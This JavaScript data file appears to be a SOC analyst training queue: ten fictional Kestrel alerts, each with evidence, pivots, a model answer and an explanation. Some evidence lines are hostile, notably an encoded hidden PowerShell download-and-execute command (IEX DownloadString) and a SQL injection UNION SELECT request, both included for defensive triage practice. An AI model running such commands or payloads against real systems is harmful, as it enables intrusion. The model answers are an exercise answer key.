window.SOC_TECHNIQUES = [
  { id: 'none', name: 'None / not applicable' },
  { id: 'T1059', name: 'T1059 Command and Scripting Interpreter' },
  { id: 'T1059.001', name: 'T1059.001 Command and Scripting Interpreter: PowerShell' },
  { id: 'T1567', name: 'T1567 Exfiltration Over Web Service' },
  { id: 'T1204.002', name: 'T1204.002 User Execution: Malicious File' },
  { id: 'T1566.001', name: 'T1566.001 Phishing: Spearphishing Attachment' },
  { id: 'T1566.002', name: 'T1566.002 Phishing: Spearphishing Link' },
  { id: 'T1110.003', name: 'T1110.003 Brute Force: Password Spraying' },
  { id: 'T1078', name: 'T1078 Valid Accounts' },
  { id: 'T1621', name: 'T1621 Multi-Factor Authentication Request Generation' },
  { id: 'T1136.002', name: 'T1136.002 Create Account: Domain Account' },
  { id: 'T1053.005', name: 'T1053.005 Scheduled Task/Job: Scheduled Task' },
  { id: 'T1496', name: 'T1496 Resource Hijacking' },
  { id: 'T1567.002', name: 'T1567.002 Exfiltration Over Web Service: Exfiltration to Cloud Storage' },
  { id: 'T1595', name: 'T1595 Active Scanning' },
  { id: 'T1190', name: 'T1190 Exploit Public-Facing Application' }
];

window.SOC_ALERT_SETS = [
  { id: 'w1-tutorial', week: 1, title: 'Tutorial queue', note: 'Model answers are shown after each submission.' }
];

window.SOC_ALERTS = [
{
  id: 'KST-1001', set: 'w1-tutorial', time: '2027-01-11 08:14 CST', source: 'Entra ID Protection', toolSeverity: 'Medium',
  title: 'Impossible travel: sign-in from Amsterdam 38 minutes after Kansas City',
  context: [['User', 'mreyes@kestrelmfg.example (Purchasing, standard user)'], ['Device', 'KST-LT-0442 (company laptop, compliant)'], ['Asset criticality', 'Standard']],
  evidence: `Sign-in 1  07:36 CST  IP 198.51.100.24   Location: Kansas City, US   App: Outlook   MFA: satisfied (Authenticator)
Sign-in 2  08:14 CST  IP 203.0.113.77   Location: Amsterdam, NL     App: Teams     MFA: satisfied (token)
Device ID on both sign-ins: KST-LT-0442 (compliant, Intune-managed)`,
  pivots: [['IP 203.0.113.77 WHOIS', 'Registered to the VPN provider Kestrel contracts for remote users. Not listed in the trusted named locations in Entra.'], ['VPN logs', 'mreyes connected to the corporate VPN at 08:11 CST from 198.51.100.24 (home ISP).']],
  answer: { disposition: 'fp', severity: 'P4', techniques: ['none', 'T1078', 'T1078.004'], escalate: false },
  explain: 'The same compliant device, MFA satisfied, and the second IP belongs to Kestrel\'s own VPN provider. The user did not travel; the VPN made it look that way. The impossible-travel condition never happened, so this is a false positive. Recommend adding the VPN egress range to the trusted named locations so this stops firing.'
},
{
  id: 'KST-1002', set: 'w1-tutorial', time: '2027-01-11 09:02 CST', source: 'EDR', toolSeverity: 'High',
  title: 'Office application spawned encoded PowerShell',
  context: [['User', 'dlang (Finance, accounts payable)'], ['Host', 'KST-FIN-WS-014 (Windows 11)'], ['Asset criticality', 'High (finance workstation)']],
  evidence: `Parent:  C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE  "Invoice_88412.docm"
Child:   C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBi...
Network: powershell.exe -> 198.51.100.201:443 (first seen in environment)
File:    C:\\Users\\dlang\\AppData\\Local\\Temp\\upd.dll written 2 seconds later`,
  pivots: [['Email gateway', 'dlang received "Invoice_88412.docm" at 08:58 from billing@vendor-payments.example (first-time sender).'], ['Decoded command (CyberChef)', 'IEX (New-Object Net.WebClient).DownloadString(\'https://198.51.100.201/a\')']],
  links: [
    { label: 'Decode the PowerShell in CyberChef', tool: 'decoder', scenario: 'w01-encoded-ps' },
    { label: 'Look up the techniques in the ATT&CK Navigator', tool: 'attack', scenario: 'blank' }
  ],
  answer: { disposition: 'tp', severity: 'P2', techniques: ['T1059.001', 'T1059', 'T1204.002', 'T1204', 'T1566.001', 'T1566'], escalate: true },
  explain: 'Word should never launch hidden, encoded PowerShell. The decoded command downloads and runs code from a never-seen IP, and a DLL appears in Temp. This is a confirmed malicious execution on a finance workstation: true positive, P2, escalate to Tier 2 and request host isolation. PowerShell (T1059.001) is the main technique; the user opening the macro document (T1204.002) and the phishing attachment (T1566.001) are also correct.'
},
{
  id: 'KST-1003', set: 'w1-tutorial', time: '2027-01-11 09:30 CST', source: 'Antivirus', toolSeverity: 'Medium',
  title: 'EICAR test file detected and quarantined',
  context: [['User', 'jsmith (IT operations)'], ['Host', 'KST-IT-WS-002'], ['Asset criticality', 'Standard']],
  evidence: `Detection: EICAR-Test-File (not a virus)
Path:      C:\\Users\\jsmith\\Downloads\\eicar.com.txt
Action:    Quarantined
SHA256:    275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f`,
  pivots: [['Change calendar', 'CHG-2207: "Quarterly AV detection test on IT workstations", approved, scheduled 09:00 to 10:00 today, owner jsmith.']],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none'], escalate: false },
  explain: 'EICAR is a harmless industry test string. The antivirus correctly detected it, and an approved change ticket covers the test. Benign true positive, P4, no escalation. Note the change ticket number in your ticket and close it.'
},
{
  id: 'KST-1004', set: 'w1-tutorial', time: '2027-01-11 10:05 CST', source: 'Perimeter firewall', toolSeverity: 'Low',
  title: 'Inbound port scan against DMZ web server (blocked)',
  context: [['Target', 'KST-WEB-01 (DMZ, customer portal front end)'], ['Source', '192.0.2.150 (internet)'], ['Asset criticality', 'High (internet-facing)']],
  evidence: `10:01:12 to 10:04:40  192.0.2.150 -> 203.0.113.10  TCP SYN to 1,184 distinct ports
Allowed: 443/tcp only (normal web traffic, 3 requests, all HTTP 200 to /)
Blocked: all other ports by default-deny rule`,
  pivots: [['IP reputation', '192.0.2.150 is listed as an internet-wide research scanner. No other Kestrel alerts from this IP.'], ['Web server logs', 'Only 3 GET requests to "/" from this IP. No logins, no errors.']],
  answer: { disposition: 'tp', severity: 'P4', techniques: ['T1595'], escalate: false },
  explain: 'This is real scanning (reconnaissance, T1595), so it is a true positive, but the firewall blocked everything except normal web traffic and nothing happened. Internet-facing systems are scanned constantly. P4: document it, confirm the firewall did its job, and close. No escalation.'
},
{
  id: 'KST-1005', set: 'w1-tutorial', time: '2027-01-11 10:40 CST', source: 'User-reported phishing', toolSeverity: 'Medium',
  title: 'User reported "DocuSign" email with link to lookalike domain',
  context: [['Reporter', 'aparker (HR)'], ['Recipients', '3 users in HR'], ['Asset criticality', 'Standard']],
  evidence: `From:     "DocuSign" <no-reply@kestre1-mfg.example>
Subject:  Please review and sign: 2027 Benefits Enrollment
Link:     hxxps://kestre1-mfg[.]example/sign/login.php
SPF: fail   DKIM: none   DMARC: fail
Domain registered 2 days ago`,
  pivots: [['Proxy logs', 'No Kestrel host has visited kestre1-mfg.example.'], ['Entra ID', 'No unusual sign-ins for the 3 recipients in the last 24 hours.']],
  links: [{ label: 'Fang and parse the link in CyberChef (paste it as the input, then Fang URL and Parse URI)', tool: 'decoder', scenario: 'scratch' }],
  answer: { disposition: 'tp', severity: 'P3', techniques: ['T1566.002', 'T1566'], escalate: false },
  explain: 'A lookalike domain ("kestre1" with the number 1), failed authentication, a 2-day-old domain, and a credential page: a true positive phishing attempt (T1566.002). No one clicked and no sign-ins look wrong, so it is P3 and Tier 1 handles it under the phishing playbook: purge the message from all 3 mailboxes, block the domain, and thank the reporter. No escalation needed.'
},
{
  id: 'KST-1006', set: 'w1-tutorial', time: '2027-01-11 11:12 CST', source: 'Entra ID sign-in logs', toolSeverity: 'High',
  title: '14 MFA push denials followed by an approval',
  context: [['User', 'rkim (Engineering manager; member of "OT Remote Access" group)'], ['Asset criticality', 'High (OT access)']],
  evidence: `10:58 to 11:09  14 sign-in attempts from 192.0.2.88 (VPS provider, Romania)
Result: MFA denied by user (x14)
11:10  Sign-in from 192.0.2.88  Result: MFA approved  Session issued
11:11  New MFA method registered: phone +40 7xx xxx xxx`,
  pivots: [['User contact', 'rkim\'s phone shows they are in a meeting in the Plant 1 conference room (badge log 10:45).'], ['Password', 'rkim\'s password appears in a breach dataset from last month.']],
  links: [{ label: 'Search for MFA techniques in the ATT&CK Navigator', tool: 'attack', scenario: 'blank' }],
  answer: { disposition: 'tp', severity: 'P1', techniques: ['T1621', 'T1078'], escalate: true },
  explain: 'Classic MFA fatigue: someone with rkim\'s password sent push after push until one was approved, then registered their own MFA method. The account has OT remote access. True positive, P1, escalate immediately: revoke sessions, remove the new MFA method, reset the password, and check what the attacker accessed. T1621 is the main technique; T1078 (valid accounts) also fits.'
},
{
  id: 'KST-1007', set: 'w1-tutorial', time: '2027-01-11 13:20 CST', source: 'Windows Security log (domain controller)', toolSeverity: 'Medium',
  title: 'New domain user account created',
  context: [['Actor', 'adm_tnguyen (IT systems administrator)'], ['Host', 'KST-DC-01'], ['Asset criticality', 'Critical (domain controller)']],
  evidence: `EventID 4720  A user account was created
  Subject: KESTREL\\adm_tnguyen
  New account: KESTREL\\helpdesk_tmp
EventID 4728  Member added to security-enabled global group
  Group: KESTREL\\Helpdesk Operators   Member: helpdesk_tmp`,
  pivots: [['Ticketing system', 'REQ-5531: "Temporary help desk account for contractor, expires 2027-02-01", approved by IT manager, assigned to adm_tnguyen.'], ['adm_tnguyen sign-ins', 'Normal workstation, business hours, MFA satisfied.']],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['T1136.002', 'T1136', 'none'], escalate: false },
  explain: 'Account creation on a domain controller always deserves a look. Here an admin created a contractor account under an approved request, from a normal workstation with MFA, into a low-privilege group. Benign true positive, P4. Record the request number. If the account were added to Domain Admins, or created with no ticket, it would be a different answer.'
},
{
  id: 'KST-1008', set: 'w1-tutorial', time: '2027-01-11 14:03 CST', source: 'Web proxy', toolSeverity: 'High',
  title: 'Host contacting known cryptocurrency mining pool every 60 seconds',
  context: [['Host', 'KST-P2-ENG-07 (Plant 2 engineering workstation)'], ['User', 'shared login "p2eng"'], ['Asset criticality', 'High (engineering workstation near OT)']],
  evidence: `Destination: pool.xmr-mine.example:443  Category: Cryptomining
Requests:    every 60s (+/- 2s) since 2027-01-09 02:14
Process (EDR): C:\\ProgramData\\WinSvc\\svchost.exe  (unsigned, wrong path)
CPU: 96% sustained for 2 days`,
  pivots: [['EDR', 'svchost.exe in C:\\ProgramData is not the real Windows svchost (which lives in System32). Created by a scheduled task "WinSvcUpdate" on 2027-01-09.']],
  links: [{ label: 'Look up the miner and the scheduled task in the ATT&CK Navigator', tool: 'attack', scenario: 'blank' }],
  answer: { disposition: 'tp', severity: 'P2', techniques: ['T1496', 'T1053.005', 'T1053'], escalate: true },
  explain: 'An unsigned fake "svchost.exe" in the wrong folder, steady mining-pool traffic, pegged CPU, and a scheduled task for persistence: a confirmed coin miner (resource hijacking, T1496). Miners often arrive with other access, and this host sits next to the plant network. True positive, P2, escalate. T1053.005 (the scheduled task) is also correct.'
},
{
  id: 'KST-1009', set: 'w1-tutorial', time: '2027-01-11 23:47 CST', source: 'DLP', toolSeverity: 'High',
  title: '2.1 GB uploaded to personal cloud storage after hours',
  context: [['User', 'bwalsh (Senior design engineer)'], ['Host', 'KST-LT-0419'], ['HR flag', 'Resignation submitted; last day 2027-01-15']],
  evidence: `23:31 to 23:46  Upload to personal cloud storage (personal account bwalsh.home@...)
Files: 412 files, 2.1 GB, *.SLDPRT, *.SLDASM, *.pdf from \\\\KST-FS-01\\Engineering\\Product-Line-B\\
DLP match: "Kestrel Confidential - Engineering" label on 388 files`,
  pivots: [['Normal behavior', 'bwalsh has never uploaded to personal cloud storage before. Typical work hours 7:00 to 16:30.']],
  answer: { disposition: 'tp', severity: 'P2', techniques: ['T1567.002', 'T1567'], escalate: true },
  explain: 'A departing engineer moving hundreds of confidential design files to a personal account late at night is a likely insider data theft (T1567.002). Treat it as a true positive and escalate. It is P2 rather than P1 under the Kestrel table: the upload finished at 23:46, before the alert fired, so no theft is still in progress, and it involves one standard user, not a privileged account or a spreading attack. Insider cases go through Tier 2, HR and legal together. Do not contact the user, and preserve the evidence.'
},
{
  id: 'KST-1010', set: 'w1-tutorial', time: '2027-01-12 01:15 CST', source: 'Network IDS', toolSeverity: 'High',
  title: 'SQL injection attempt against customer portal',
  context: [['Target', 'KST-WEB-01 customer portal'], ['Source', '10.20.5.40 (internal)'], ['Asset criticality', 'High']],
  evidence: `Signature: SQL Injection attempt - UNION SELECT in URI
GET /orders?id=1%20UNION%20SELECT%20NULL,NULL--  ->  HTTP 500
Source 10.20.5.40 generated 3,912 IDS alerts between 01:00 and 01:30 across 22 signatures`,
  pivots: [['Asset inventory', '10.20.5.40 is KST-VSCAN-01, the Greenbone vulnerability scanner.'], ['Change calendar', 'CHG-2210: "Monthly authenticated web app scan of KST-WEB-01", approved, 01:00 to 03:00.']],
  links: [{ label: 'Look up 10.20.5.40 in the asset inventory (Kestrel Search)', tool: 'search', q: '| inputlookup kestrel_assets | search ip="10.20.5.40" | table ip, host, owner, dept, criticality', datasets: ['w03-kestrel-assets'] }],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['T1190', 'none'], escalate: false },
  explain: 'The traffic really is SQL injection testing, so the IDS was right, but it comes from Kestrel\'s own scanner during an approved scan window. Benign true positive, P4. One useful note for the tuning log: suppress IDS alerts from the scanner IP during approved scan windows only, not all the time. The HTTP 500 response is worth passing to the web team as a scan finding.'
}
];
